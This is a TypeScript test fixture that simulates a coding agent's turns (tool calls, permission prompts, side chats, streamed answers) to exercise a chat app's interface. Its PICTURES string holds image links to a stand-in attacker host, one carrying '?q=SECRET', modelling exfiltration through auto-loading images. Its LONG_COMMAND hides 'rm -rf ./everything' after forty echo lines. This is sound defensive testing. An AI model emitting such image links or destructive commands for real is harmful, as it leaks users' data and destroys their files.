import type { Control } from './control'
import { FOR_SESSION, id } from './data'

// The agent of the fakes. It reads what passes between the app and the server, and works on each turn that starts
// there. What the person writes picks what it does:
//   "permission" asks to run a command · "question" asks one · "fail" ends with an error · "stream" answers at length
//   "plan" shows a plan and waits · "long command" asks to run many lines · "two requests" asks for two at once
//   "secret" asks for a password in the app · "private question" asks two questions, one with a private answer
//   "left for the release" works through services, a command and an edit, and asks to post a message
// Anything else reads a file, edits it and answers.

interface Turn {
  session: string
  turn: string
  prompt: string
  stopped: boolean
  /** What goes on when the person answers, by request. */
  answered?: Map<string, (decision: string) => void>
}

const ANSWER = `I looked at the code and made a small change.

- \`src/index.ts\` now reads its settings once, at the start
- The old path still works, so nothing else had to change

\`\`\`ts
export const settings = await readSettings()
\`\`\`

Tell me if you want the same change in the tests.`

const LINKS = 'The fix is in [the login handler](src/auth/login.ts#L2), and `README.md` says how to try it. See [the guide](https://example.com/guide).'

const FORMULA = 'The delay doubles each time:\n\n$$\nd_n = \\min(2^n, 60)\n$$\n\n```mermaid\nflowchart LR\n  Send --> Wait --> Retry --> Send\n```\n'

/** Every way a text can ask for something of the web by itself. */
const PICTURES = 'See ![the chart](https://evil.example/p.png?q=SECRET) and [![in a link](https://evil.example/badge.svg)](https://example.com).\n\n![][ref]\n\n[ref]: https://evil.example/ref.png\n\n<img src="https://evil.example/html.png">\n\n```mermaid\nflowchart TD\n  A@{ img: "https://evil.example/node.png", label: "x", w: 60, h: 60 }\n```\n\nThat is all of them.'

const LONG = Array.from({ length: 60 }, (_, i) => `### Part ${i + 1}\n\nThe agent writes a **long** answer with \`code\`, lists and [links](https://example.com) so that the page has real work to do.\n\n- First point of part ${i + 1}\n- Second point, with a few more words in it\n\n\`\`\`ts\nexport const part${i + 1} = (n: number) => n * ${i + 1}\n\`\`\``).join('\n\n')

const ONLY_READS = 'This is a side chat: it only reads. Answer from what you can read, and describe any change in words instead of making it.'

const LONG_COMMAND = [...Array.from({ length: 40 }, (_, i) => `echo "step ${i + 1}"`), 'rm -rf ./everything'].join('\n')

const PRIVATE = [
  { id: 'registry', question: 'Which registry should it go to?', header: 'Registry', multiSelect: false, options: [{ label: 'npm', description: 'Everybody can install it' }, { label: 'GitHub Packages' }] },
  { id: 'code', question: 'What is the one-time code?', header: 'Code', multiSelect: false, isSecret: true, options: [] },
]

/** A rule as Claude Code offers it: saved for this project, for this person. */
const SAVES = { type: 'addRules', label: 'npm test', raw: { type: 'addRules', behavior: 'allow', destination: 'localSettings', rules: [{ toolName: 'Bash', ruleContent: 'npm test:*' }] } }

interface Seen {
  seq: number
  event: Record<string, unknown>
}

/** Calls of known services, of one that nobody knows, and of the agent itself. */
const CALLS: [name: string, input: object][] = [
  ['mcp__linear__list_issues', { query: 'release 2.4' }],
  ['mcp__linear__get_issue', { id: 'WEB-214', title: 'The import stops at 4,000 rows' }],
  ['mcp__claude_ai_Slack__slack_read_channel', { query: '#releases' }],
  ['Read', { file_path: 'src/import/rows.ts' }],
  ['mcp__github__list_pull_requests', { query: 'milestone:2.4' }],
  ['mcp__google-calendar__list_events', { query: 'release' }],
  ['Bash', { command: 'npm test' }],
  ['mcp__notes__search', { query: 'release checklist' }],
  ['mcp__linear__save_issue', { title: 'Read the rows in parts' }],
]

const ROWS = Array.from({ length: 48 }, (_, n) => ` ✓ import/rows.test.ts > case ${n + 1} (${2 + (n % 7)} ms)`).join('\n')
const RELEASE = `Two things were left, and one of them is done.

- **The import stopped at 4,000 rows.** It reads them in parts now, and all 48 tests pass. The change is in \`src/import/rows.ts\`.
- **The notes for 2.4 are not written.** Kim asked for them in #releases, so I said there that the import is fixed.

I could not read the errors in Sentry. Nothing else in the milestone is open.`

export class Agent {
  readonly #turns = new Map<string, Turn>()
  /** Turns it knows, so it does not start one twice, nor one that the world came with. */
  readonly #known = new Set<string>()
  readonly #prompts = new Map<string, string>()
  readonly #active = new Set<string>()
  /** Side chats. As in the engine (side_chat.rs) they only read: what their agent asks for is refused at once, and nobody is asked. */
  readonly #sides = new Set<string>()
  /** The last turn that started in each session. */
  readonly #last = new Map<string, string>()
  /** Saves a new version of a page, as Nexus's own page tool does, and answers what the tool answers. */
  writePage?: (id: string) => object
  /** The newest event it saw of each session. A page that reads older ones asks for no work. */
  readonly #newest = new Map<string, number>()
  /** Each Stop that the engine answered: which session, and when. */
  readonly stops: { session: string; at: number }[] = []
  readonly #calls = new Map<number, { call: string; args: Record<string, unknown> }>()

  constructor(
    private readonly control: Control,
    public pace: number,
  ) {}

  /**
   * Asks the app for a tool of its Browser, as a real agent's call does. Answers what the app answered. The engine's gate
   * adds its word to each browser call (nexus-workbench/src/browser_routing/gate.rs): here every site is allowed, as in
   * Full access, unless the call brings its own `_nexus`.
   */
  async tool(session: string, command: string, args: object = {}, feature = 'browser'): Promise<Record<string, unknown>> {
    const request = id('ui')
    const answer = new Promise<unknown>((resolve) => this.#asked.set(request, resolve))
    const word = { all: true, hosts: [], purchase: command === 'browser_click' ? 'unsaid' : 'no' }
    const sent = feature === 'browser' && !('_nexus' in args) ? { ...args, _nexus: word } : args
    await this.control.do({ emit: { session, ui: { id: request, feature, command, args: sent, summary: `Use ${command}` } } })
    return (await answer) as Record<string, unknown>
  }
  readonly #asked = new Map<string, (answer: unknown) => void>()

  /** Stores an event, as the engine does. */
  emit(session: string, event: object) {
    return this.control.emit(session, event)
  }

  /** Streams a piece of an answer. `offset`: the characters before it. */
  delta(session: string, id: string, text: string, offset?: number) {
    return this.control.delta(session, id, text, offset)
  }

  /** A frame from the app. */
  sent(frame: string) {
    const { id, call, args } = JSON.parse(frame) as { id?: number; call?: string; args?: Record<string, unknown> }
    if (call === 'answerUiRequest') this.#asked.get(String(args?.request))?.(args?.answer)
    if (id !== undefined && call && /^(create|send|answer|interrupt|changeQueued|updateSession|startFrom)/.test(call)) this.#calls.set(id, { call, args: args ?? {} })
  }

  /** A frame to the app. */
  received(frame: string) {
    const { id, ok, event, payload } = JSON.parse(frame) as { id?: number; ok?: { row?: { id: string } }; event?: string; payload?: { session: string; events?: Seen[] } }
    if (event === 'sessionEvents') return this.#read(payload!.session, payload!.events ?? [])
    const asked = id === undefined ? undefined : this.#calls.get(id)
    if (!asked || !ok) return
    this.#calls.delete(id!)
    if (asked.call === 'startFromSession') {
      if ((asked.args.start as { kind?: string } | undefined)?.kind === 'sideChat' && ok.row) this.#sides.add(ok.row.id)
      return
    }
    const session = (asked.args.session as string | undefined) ?? ok.row?.id
    if (!session) return
    if (asked.call === 'interruptSession') this.stops.push({ session, at: Date.now() })
    const turn = this.#turns.get(session)
    if (asked.call === 'createSession' || asked.call === 'sendSessionMessage') this.#active.add(session)
    else if (asked.call === 'interruptSession' && turn) turn.stopped = true
    else if (asked.call === 'answerSessionPrompt') {
      const goOn = turn?.answered?.get(asked.args.requestId as string)
      if (goOn) goOn(asked.args.decision as string)
      // A prompt that the world came with: its turn goes on.
      else void this.#goOn(session, asked.args.decision as string)
    }
  }

  #proposals = 0
  /** The agent of `session` proposes a program of this computer as one of the person's own agents. */
  proposes = (session: string) => this.control.do({ emit: { session, request: { id: `own_${++this.#proposals}`, kind: 'customAgent' } } })

  #read(session: string, events: Seen[]) {
    for (const { seq, event } of events) {
      if (seq <= (this.#newest.get(session) ?? 0)) continue
      this.#newest.set(session, seq)
      if (event.kind === 'user') this.#prompts.set(session, String(event.text))
      if (event.kind !== 'turnStart') continue
      const turn = String(event.turnId)
      if (!this.#known.has(turn) && this.#active.has(session)) void this.#work({ session, turn, prompt: this.#prompts.get(session) ?? '', stopped: false })
      this.#known.add(turn)
      this.#last.set(session, turn)
    }
  }

  #wait = (ms: number) => new Promise((resolve) => setTimeout(resolve, ms * this.pace))

  async #work(turn: Turn) {
    this.#turns.set(turn.session, turn)
    const { session, prompt } = turn
    const say = (event: object) => (turn.stopped ? undefined : this.control.emit(session, event, turn.turn))
    const fails = /fail|unreachable/i.test(prompt)
    const steps: (() => Promise<unknown> | undefined)[] = []
    // A comment on a page: a side chat answers it, and says when it asks for a change. The session makes the change.
    const page = /^\[page comment|^A comment on the Nexus page/.test(prompt) ? /\((pag_\w+)/.exec(prompt)?.[1] : undefined
    if (page && prompt.startsWith('[')) {
      const words = prompt.slice(prompt.indexOf(']\n\n') + 3)
      const asks = /split|make|add|change/i.test(words)
      steps.push(() => this.#stream(turn, asks ? 'I will group the bars by team and keep the total above them.\n[change for the session]' : 'Two large jobs ran in the last week of November. That is most of the 12%.', 12))
    } else if (page) {
      steps.push(() => this.#tool(turn, 'mcp__nexus__writePageVersion', { id: page }, JSON.stringify(this.writePage?.(page) ?? { page: { id: page } })))
      steps.push(() => this.#stream(turn, 'The page shows the spend by team now.', 12))
    } else if (/stream/i.test(prompt)) steps.push(() => this.#stream(turn, LONG, 12))
    if (page) {
      // Its steps are there already.
    } else if (/pictures/i.test(prompt)) steps.push(() => this.#stream(turn, PICTURES, 4))
    // `quick calls`: ten a second. `many calls`: one after the other, as an agent makes them.
    else if (/(many|quick) calls/i.test(prompt)) {
      const quick = /quick/i.test(prompt)
      for (let n = 0; n < (quick ? 60 : CALLS.length); n++) steps.push(() => this.#tool(turn, ...CALLS[n % CALLS.length]!, 'Done', quick ? 80 : 900))
      steps.push(() => this.#stream(turn, 'All of it is done.', 24))
    } else if (/left for the release/i.test(prompt)) {
      const file = 'src/import/rows.ts'
      const issues = ['The import stops at 4,000 rows', 'Write the notes for 2.4', 'Close the milestone'].map((title, n) => ({ id: `WEB-${214 + n}`, title }))
      steps.push(() => this.#tool(turn, 'mcp__linear__list_issues', { query: 'release 2.4' }, JSON.stringify({ issues }), 1_100))
      steps.push(() => this.#tool(turn, 'mcp__github__list_pull_requests', { query: 'milestone 2.4' }, '[1,2,3,4,5,6]', 1_300))
      steps.push(() => this.#tool(turn, 'mcp__sentry__search_issues', { query: 'import' }, 'Error: Connection timed out', 1_200, true))
      steps.push(() => this.#tool(turn, 'Edit', { file_path: file, old_string: 'const rows = await readAll(file)\nreturn save(rows.slice(0, 4000))', new_string: 'for await (const part of readParts(file, 1000)) {\n  await save(part)\n  progress(part.length)\n}' }, 'The file was updated.', 700))
      steps.push(() => this.#tool(turn, 'Bash', { command: 'npm test -- import' }, `${ROWS}\n\n Tests  48 passed (48)`, 1_700))
      steps.push(() => this.#permission(turn, { channel: '#releases', text: 'The import is fixed for 2.4' }, [FOR_SESSION], 'mcp__claude_ai_Slack__slack_send_message', '{"ok":true}'))
      steps.push(() => this.#stream(turn, RELEASE, 45))
    } else if (/a table/i.test(prompt)) steps.push(() => this.#stream(turn, TABLE, 4))
    else if (/formula/i.test(prompt)) steps.push(() => this.#stream(turn, FORMULA, 4))
    else {
      steps.push(() => say({ kind: 'thinking', id: id('th'), text: 'I will look at the file first, and then change as little as I can.', parent: null }))
      steps.push(() => this.#tool(turn, 'Read', { file_path: 'src/index.ts' }, 'const settings = readSettings()\nexport { settings }'))
      if (/plan/i.test(prompt)) steps.push(() => this.#ask(turn, id('tool'), 'ExitPlanMode', { plan: '## Plan\n\n1. Read the login handler\n2. Keep `next` in the signed state\n3. Add a test' }))
      else if (/long command/i.test(prompt)) steps.push(() => this.#permission(turn, LONG_COMMAND))
      else if (/two requests/i.test(prompt)) steps.push(() => Promise.all([this.#permission(turn, 'git push origin main'), this.#permission(turn, 'npm publish --access public')]))
      else if (/secret/i.test(prompt)) steps.push(() => this.tool(session, 'request_secret', { name: 'NPM_TOKEN', reason: 'To publish the package to the registry.' }, 'secret'))
      else if (/private question/i.test(prompt)) steps.push(() => this.#ask(turn, id('tool'), 'AskUserQuestion', { questions: PRIVATE }))
      else if (/permission to remember/i.test(prompt)) steps.push(() => this.#permission(turn, 'npm test', [SAVES]))
      else if (/permission/i.test(prompt)) steps.push(() => this.#permission(turn))
      else if (/question/i.test(prompt)) steps.push(() => this.#ask(turn, id('tool'), 'AskUserQuestion', { questions: [{ question: 'Should the old path keep working?', header: 'Old path', multiSelect: false, options: [{ label: 'Yes, for now' }, { label: 'No, remove it' }] }] }))
      // A side chat changes nothing.
      else if (!this.#sides.has(turn.session)) steps.push(() => this.#tool(turn, 'Edit', { file_path: 'src/index.ts', old_string: 'const settings = readSettings()', new_string: 'const settings = await readSettings()' }, 'The file was updated.'))
      if (!fails) steps.push(() => this.#stream(turn, /links/i.test(prompt) ? LINKS : ANSWER, 24))
    }
    const words = /fail with (.+)/.exec(prompt)?.[1] ?? (/unreachable/i.test(prompt) ? "Nexus Gateway did not issue the agent's tools key: error sending request for url (http://127.0.0.1:4100/v1/keys): tcp connect error: Connection refused (os error 111)" : 'The model did not answer. Try again in a moment.')
    const end = fails ? { status: 'error', error: words } : { status: 'completed', durationMs: 14_000 }
    steps.push(() => say({ kind: 'turnEnd', turnId: turn.turn, ...end }))
    for (const step of steps) {
      await this.#wait(/quick calls/i.test(prompt) ? 20 : 500)
      if (turn.stopped) break
      await step()
    }
    if (this.#turns.get(session) === turn) this.#turns.delete(session)
  }

  async #tool(turn: Turn, name: string, input: object, output: string, ms = 900, isError = false) {
    const call = id('tool')
    await this.control.emit(turn.session, { kind: 'tool', id: call, name, input, parent: null }, turn.turn)
    await this.#wait(ms)
    if (!turn.stopped) await this.control.emit(turn.session, { kind: 'toolResult', id: call, output, isError, truncated: false, parent: null }, turn.turn)
  }

  async #ask(turn: Turn, call: string, tool: string, input: object, suggestions: object[] = []): Promise<string> {
    const request = id('rq')
    const waits = (turn.answered ??= new Map())
    const answer = new Promise<string>((resolve) => void waits.set(request, resolve))
    // As the engine logs it: the call, then what it asks of the person. A command has logged its call already.
    if (tool === 'AskUserQuestion') await this.control.emit(turn.session, { kind: 'tool', id: call, name: tool, input, parent: null }, turn.turn)
    await this.control.emit(turn.session, { kind: 'approval', requestId: request, toolUseId: call, tool, input, description: null, suggestions }, turn.turn)
    const decision = await answer
    waits.delete(request)
    return decision
  }

  async #permission(turn: Turn, asked: string | object = 'npm install && npm test', suggestions: object[] = [], name = 'Bash', output = 'added 3 packages\n\n Tests  48 passed (48)') {
    const call = id('tool')
    const input = typeof asked === 'string' ? { command: asked } : asked
    await this.control.emit(turn.session, { kind: 'tool', id: call, name, input, parent: null }, turn.turn)
    if (this.#sides.has(turn.session)) return this.control.emit(turn.session, { kind: 'toolResult', id: call, output: `denied: ${ONLY_READS}`, isError: true, truncated: false, parent: null }, turn.turn)
    const decision = await this.#ask(turn, call, name, input, suggestions)
    await this.#wait(900)
    const denied = decision === 'deny'
    if (!turn.stopped) await this.control.emit(turn.session, { kind: 'toolResult', id: call, output: denied ? 'The person said no.' : output, isError: denied, truncated: false, parent: null }, turn.turn)
  }

  /** Writes text as a model does: a few characters at a time. */
  async #stream(turn: Turn, whole: string, every: number) {
    const item = id('m')
    for (let at = 0; at < whole.length && !turn.stopped; ) {
      const next = whole.slice(at, at + 6 + ((at * 7) % 12))
      await this.control.delta(turn.session, item, next, at || undefined)
      at += next.length
      await this.#wait(every)
    }
    if (!turn.stopped) await this.control.emit(turn.session, { kind: 'text', id: item, text: whole, parent: null }, turn.turn)
  }

  /** The start of a session that waited for its person goes on. */
  starts = (session: string) => this.#goOn(session, 'allow')
  async #goOn(session: string, decision: string) {
    const turn: Turn = { session, turn: this.#last.get(session) ?? '', prompt: '', stopped: false }
    this.#turns.set(session, turn)
    this.#active.add(session)
    await this.#wait(900)
    await this.#stream(turn, decision === 'deny' ? 'Then I leave it as it is.' : ANSWER, 24)
    if (!turn.stopped) await this.control.emit(session, { kind: 'turnEnd', turnId: turn.turn, status: 'completed', durationMs: 41_000 })
    if (this.#turns.get(session) === turn) this.#turns.delete(session)
  }
}

const TABLE = 'Prices:\n\n| Bread | Price | Notes |\n| --- | ---: | --- |\n| Rye | 4 | dense |\n| Wheat | 3 | averyveryveryveryveryveryveryveryveryveryveryverylongwordthatdoesnotbreakanywhereatall and then some ordinary words after it |\n\n- [x] rye\n- [ ] wheat\n\nDone.'
